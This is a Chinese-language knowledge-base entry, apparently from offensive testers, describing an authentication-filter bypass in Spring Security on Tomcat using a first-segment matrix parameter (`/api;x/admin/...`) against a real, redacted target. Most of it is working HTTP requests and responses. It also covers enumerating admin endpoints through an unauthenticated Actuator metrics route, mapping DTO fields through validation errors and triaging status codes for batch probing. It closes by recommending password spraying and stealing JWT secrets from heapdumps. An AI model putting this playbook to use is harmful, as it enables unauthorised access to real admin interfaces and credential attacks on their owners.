# Spring Security 首段矩阵参数（URL path parameter，`;x`）双过滤器绕过

> 实测靶标：`<TARGET>`（Spring Boot + Spring MVC + Tomcat，Cloudflare 前置，应用统一 JSON 信封 `{"code":int,"message":str,"data":any}`）。
> 与 KB `spring-security-percent-encoded-first-segment-auth-filter-by`（`/%61pi/` 编码首段）**不是同一机制**，见文末对比。

## 一句话原理

Tomcat 在派发前会把 URI **路径段内的矩阵参数**（`;name=value`，RFC 3986 的 path parameter）剥离，得到规范路径再做 servlet/controller 映射：

```
GET /api;x/admin/devices
  ├─ Spring Security 过滤器看到原始 requestURI = "/api;x/admin/devices"
  │    前缀匹配 "/api/admin/**" → 不命中 → 放行（admin 认证过滤器被跳过）
  ├─ 同链上的设备过滤器（要求 header/参数带 deviceId）也按前缀或路径判定 → 同样不命中 → 放行
  └─ Tomcat 剥离 ";x" → "/api/admin/devices" → AdminController.devices()
```

关键收益：本靶上双斜杠 `//` 只能跳过 admin 认证过滤器（仍 40101 device id required），而**首段矩阵参数同时跳过两道过滤器**，请求直接执行到控制器方法体。

## 与编码首段绕过（KB 941）的差异

| | `/%61pi/admin/**`（KB 941） | `/api;x/admin/**`（本条） |
|---|---|---|
| 触发层 | Tomcat 百分号**解码** | Tomcat **剥离矩阵参数**（path parameter） |
| 绕过范围 | 仅 admin 认证过滤器 | admin 认证过滤器 **+ 设备过滤器** |
| 最强回显 | 400 validation failed / 500 NPE | 500 NPE / 403 方法级 / 400 validation failed |
| 客户端要求 | `curl --path-as-is` | `curl --path-as-is`（同样不能归一化） |

> 纠正：KB 941 里"不要用 `;`，Tomcat/StrictHttpFirewall 会直接 400"只适用于 `/api/admin/;x/...` 这类段尾/中间形态；挂在**被比较的首段末尾**的 `/api;x/admin/...` 在本靶实测有效。

## 适用前提（缺一不可）

- Spring Boot + **Spring MVC + Tomcat**（WebFlux / Reactor Netty 栈行为不同，未验证）；
- 鉴权是**路径前缀匹配**：`requestMatchers("/api/admin/**")`、自写 `OncePerRequestFilter` 的 `getRequestURI().startsWith(...)` 等；
- 前置 nginx / CDN **不**做 URI 归一化、不拒绝分号（`merge_slashes`、URI normalize 会吃掉差异）；
- 只能击穿**过滤器层**；控制器内的 `@PreAuthorize`、`SecurityContext` 取值、业务权限判断仍然生效。

## 复现步骤（每步只改路径，body / header 完全一致）

所有请求：`curl --path-as-is --noproxy '*'`（Windows `curl.exe`），或 python `http.client` 直发原始 request line。`X-Console-Request: browser-v2` 是前端约定，非必需。

### 0) 基线：canonical 路径被 admin 认证过滤器拦

```http
GET /api/admin/devices HTTP/1.1
Host: <TARGET>
X-Console-Request: browser-v2
Accept: application/json
```

```http
HTTP/1.1 401 Unauthorized
{"code":40110,"message":"auth required","data":null}
```

### 1) 半绕对照：双斜杠只跳过 admin 过滤器

```http
GET /api//admin/devices HTTP/1.1
Host: <TARGET>
X-Console-Request: browser-v2
Accept: application/json
```

```http
HTTP/1.1 401 Unauthorized
{"code":40101,"message":"device id required","data":null}
```

判读：admin 认证过滤器确实被跳过了（否则是 40110），但设备过滤器拦住了它。**这一步很值钱**：它证明"绕过认证过滤器"和"绕过设备过滤器"是两回事。

### 2) 正控：首段矩阵参数，两道过滤器一起跳过

```http
GET /api;x/admin/devices HTTP/1.1
Host: <TARGET>
X-Console-Request: browser-v2
Accept: application/json
```

```http
HTTP/1.1 500 Internal Server Error
{"code":50000,"message":"internal error","data":null}
```

判读：500 是控制器方法体里 `SecurityContext.getAuthentication()` 为 null 触发的 NPE —— **请求已执行到 handler 内部**，比 400 更能定性。

同族等价变体（本靶均有效，可任选其一复测）：

```
/api;/admin/devices
/api;x=1/admin/devices
```

### 3) 方法级鉴权仍在：证明绕过的是过滤器而非全部鉴权

```http
GET /api;x/admin/api-keys HTTP/1.1
Host: <TARGET>
X-Console-Request: browser-v2
Accept: application/json
```

```http
HTTP/1.1 403 Forbidden
{"code":40310,"message":"forbidden","data":null}
```

判读：40310 由控制器/方法级鉴权产出，**不是**过滤器的 40110/40101 —— 进一步确认过滤器已被越过。

### 4) 写接口：未认证即可触发 @Valid，枚举 DTO 字段

```http
POST /api;x/admin/users HTTP/1.1
Host: <TARGET>
X-Console-Request: browser-v2
Content-Type: application/json

{}
```

```http
HTTP/1.1 400 Bad Request
{"code":40001,"message":"validation failed","data":{"password":"must not be blank","username":"must not be blank"}}
```

同法可摸清其余写接口的字段契约（本靶实测）：

| 请求（空体） | 响应 data |
|---|---|
| `POST /api;x/admin/apps` | `{"name":"must not be blank"}` |
| `POST /api;x/admin/delivery/tasks` | `{"deviceId":"must not be blank","kind":"must not be blank"}` |

### 5) 拿到精确端点清单（配合未授权 Actuator）

```http
GET /actuator/metrics/http.server.requests HTTP/1.1
Host: <TARGET>
Accept: application/json
```

```http
HTTP/1.1 200 OK
{"availableTags":[{"tag":"uri","values":["/api/admin/api-keys","/api/admin/users","/api/admin/devices/{deviceId}/balances", ...]}]}
```

本靶导出 **89 条**内部路由（`/api/admin/**`、`/api/worker/ipa/**`、`/api/v1/**`、`/api/v2/**`），套上 `;x` 前缀即可批量探测。详见 KB `springboot-actuator-unauth-metrics-uri-endpoint-map`。

## 状态码分档（批量探测时按此读）

| 响应 | 含义 | 价值 |
|---|---|---|
| 200 + data | 完全未授权读取，授权层也缺 | critical |
| 400 `{"code":40001,"message":"validation failed"}` | 进控制器，`@Valid` 先于 `@PreAuthorize` 执行 | 认证层已破，可枚举 DTO 字段 |
| 403 `{"code":40310}` | 进控制器，方法级鉴权拦截 | 认证层已破，需合法管理员 |
| 500 `{"code":50000}` | 进控制器，空 SecurityContext NPE | 认证层已破，可判定哪些 handler 依赖身份 |
| 401 `40110` / `40101` | 该端点不在此绕过链上 / 前置层吃掉了分号 | 此路不通 |
| 404 | 路由不存在，或 handler 直查业务实体 | 无信息 |

## 边界：本条实测未取得的收益（别把它当"已拿后台"）

零凭据下本靶能到达的就是上面这些，**没有拿到后台数据，也没有写成功**：

- `GET /api;x/admin/devices`、`/users` → 500 NPE（空 SecurityContext）
- `GET /api;x/admin/config` → 404 `{"code":40400,"message":"api/admin/config"}`（路由不存在）
- `GET /api;x/admin/devices/{uuid}/balances` → 404 `{"code":40401,"message":"device not found"}`（handler 直查库，缺真实 deviceId）
- `POST /api;x/admin/users` 补全参数（`{"username":"sxwu...","password":"<REDACTED>"}`）→ 500；随后 `POST /api/v1/auth/login` 同账号 → 401 `{"code":40111,"message":"invalid credentials"}` ⇒ **用户未落库**
- `POST /api;x/admin/apps` 补全 `{"name":"..."}` → 500（无 appId 返回）

结论：这是**纵深防御失效**（认证 + 设备双过滤器被击穿），不是完整未授权访问。下一步应转向"取得一个合法管理员身份"（弱口令/口令喷洒、前端 bundle 或 heapdump 里的 JWT/密钥、JWT 弱密钥/alg 混淆），拿到 token 后再用 `;x` 前缀去绕 IP 白名单/频控/审计等额外挂在 `/api/admin` 上的规则。

## 失败时的常见原因

1. **客户端先归一化**：curl 不加 `--path-as-is` 会把 `//`、`;` 处理掉；requests/urllib3 也会归一化路径。必须核对 `curl -v` 里 request line 是否原样发出，或用 `http.client` 直发。
2. **分号位置错**：只有挂在比较首段末尾（`/api;x/admin/...`）有效；`/api/admin/;x/...`、段尾分号多被 `StrictHttpFirewall` 直接 400。
3. **前置层归一化**：nginx `merge_slashes on`、CDN URI normalize 会在 Tomcat 之前改写/拒绝。看 `Server:` 头与 400 页归属判断拦截方。
4. **匹配器按解码/归一化路径比较**：部分 Spring Security 配置（`UrlPathHelper.setUrlDecode(true)` 等）或自定义 filter 自己先 normalize，则 `;x` 也命中规则，返回 40110 —— 方向错误，转打凭据。
5. **代理 / TUN / fake-IP 环境**：必须 `--noproxy '*'`（python `trust_env=False`），否则拿到的是本地代理的响应。
6. **把 404 当绕过**：401 变 404 只是路由没匹配上，控制器没执行。

## 跨目标使用提醒

机制依赖 Tomcat 对 path parameter 的剥离 + 过滤器用 raw URI 前缀匹配，**不同 Spring Security 版本 / 不同容器 / 前置 nginx 配置结论可能相反**。换目标必须重跑基线（401 40110）、半绕对照（`//` → 401 40101）、正控（`;x` → 非 401）三条 A/B，不要跨目标套结论。